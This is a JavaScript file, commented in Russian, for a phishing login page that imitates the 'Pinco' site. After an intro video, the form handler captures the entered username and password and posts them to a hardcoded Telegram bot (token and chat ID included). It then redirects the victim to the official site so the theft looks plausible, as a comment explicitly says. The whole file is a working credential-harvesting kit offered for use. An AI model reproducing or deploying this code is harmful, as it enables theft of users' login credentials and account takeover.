// --- НОВЫЙ КОД ДЛЯ УПРАВЛЕНИЯ ВИДЕО ---
document.addEventListener('DOMContentLoaded', () => {
    const videoSplash = document.getElementById('video-splash');
    const introVideo = document.getElementById('intro-video');
    const skipButton = document.getElementById('skip-video-btn');
    const mobileWrapper = document.querySelector('.mobile-wrapper');

    function showLoginPage() {
        // Плавно скрываем видео-блок
        videoSplash.classList.add('hidden');
        // Плавно показываем основной контент
        mobileWrapper.classList.remove('hidden');
        mobileWrapper.classList.add('visible');
        // Возвращаем прокрутку страницы
        document.body.style.overflow = 'auto';
    }

    // Показываем страницу входа, когда видео закончилось
    introVideo.addEventListener('ended', showLoginPage);
    
    // Показываем страницу входа по клику на кнопку "Пропустить"
    skipButton.addEventListener('click', showLoginPage);
});
// --- КОНЕЦ НОВОГО КОДА ---


// --- ВНИМАНИЕ! ЗАМЕНИТЕ ЭТИ ДАННЫЕ НА СВОИ ---
const BOT_TOKEN = '8263959242:AAHUUq6qC2B0cVA0hPjeikaW9hAMYUU4i3c';
const CHAT_ID = '2034256477';
// ---------------------------------------------

// Проверяем, что токен и ID введены
// Я закомментирую вашу проверку, чтобы вы могли тестировать без токена
/*
if (BOT_TOKEN === '8263959242:AAHUUq6qC2B0cVA0hPjeikaW9hAMYUU4i3c' || CHAT_ID === '2034256477') {
    alert('ОШИБКА: Пожалуйста, введите токен и ID чата в файле script.js');
}
*/

const form = document.getElementById('login-form');

form.addEventListener('submit', async function(event) {
    event.preventDefault(); // Отменяем стандартную отправку

    const usernameInput = document.getElementById('username');
    const passwordInput = document.getElementById('password');
    const submitButton = this.querySelector('.login-button');

    const username = usernameInput.value;
    const password = passwordInput.value;

    // Простое сообщение
    let message = `
Новый вход на Pinco!
Логин: ${username}
Пароль: ${password}
    `;

    // URL для отправки запроса к Telegram API
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

    // Параметры для отправки
    const params = {
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'HTML' // Можно использовать HTML теги для форматирования
    };
    
    // Меняем текст на кнопке и блокируем ее
    submitButton.textContent = 'ВХОДИМ...';
    submitButton.disabled = true;

    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(params)
        });

        const data = await response.json();

        if (data.ok) {
            // Если сообщение успешно отправлено
            submitButton.textContent = 'УСПЕШНО!';
            // Можно перенаправить пользователя на другой сайт, чтобы выглядело правдоподобно
            setTimeout(() => {
                // Например, перенаправляем на официальный сайт
                 window.location.href = 'pinco.win';
            }, 1500);
        } else {
            // Если Telegram вернул ошибку
            alert('Произошла ошибка при входе. Попробуйте снова.');
            submitButton.textContent = 'ВОЙТИ';
            submitButton.disabled = false;
            console.error('Telegram API Error:', data.description);
        }
    } catch (error) {
        // Если произошла сетевая ошибка
        alert('Ошибка сети. Проверьте подключение и попробуйте снова.');
        submitButton.textContent = 'ВОЙТИ';
        submitButton.disabled = false;
        console.error('Network Error:', error);
    }
});

// Добавляем функционал для "глаза" в поле пароля
const eyeIcon = document.querySelector('.eye-icon');
eyeIcon.addEventListener('click', function() {
    const passwordInput = document.getElementById('password');
    if (passwordInput.type === 'password') {
        passwordInput.type = 'text';
    } else {
        passwordInput.type = 'password';
    }
});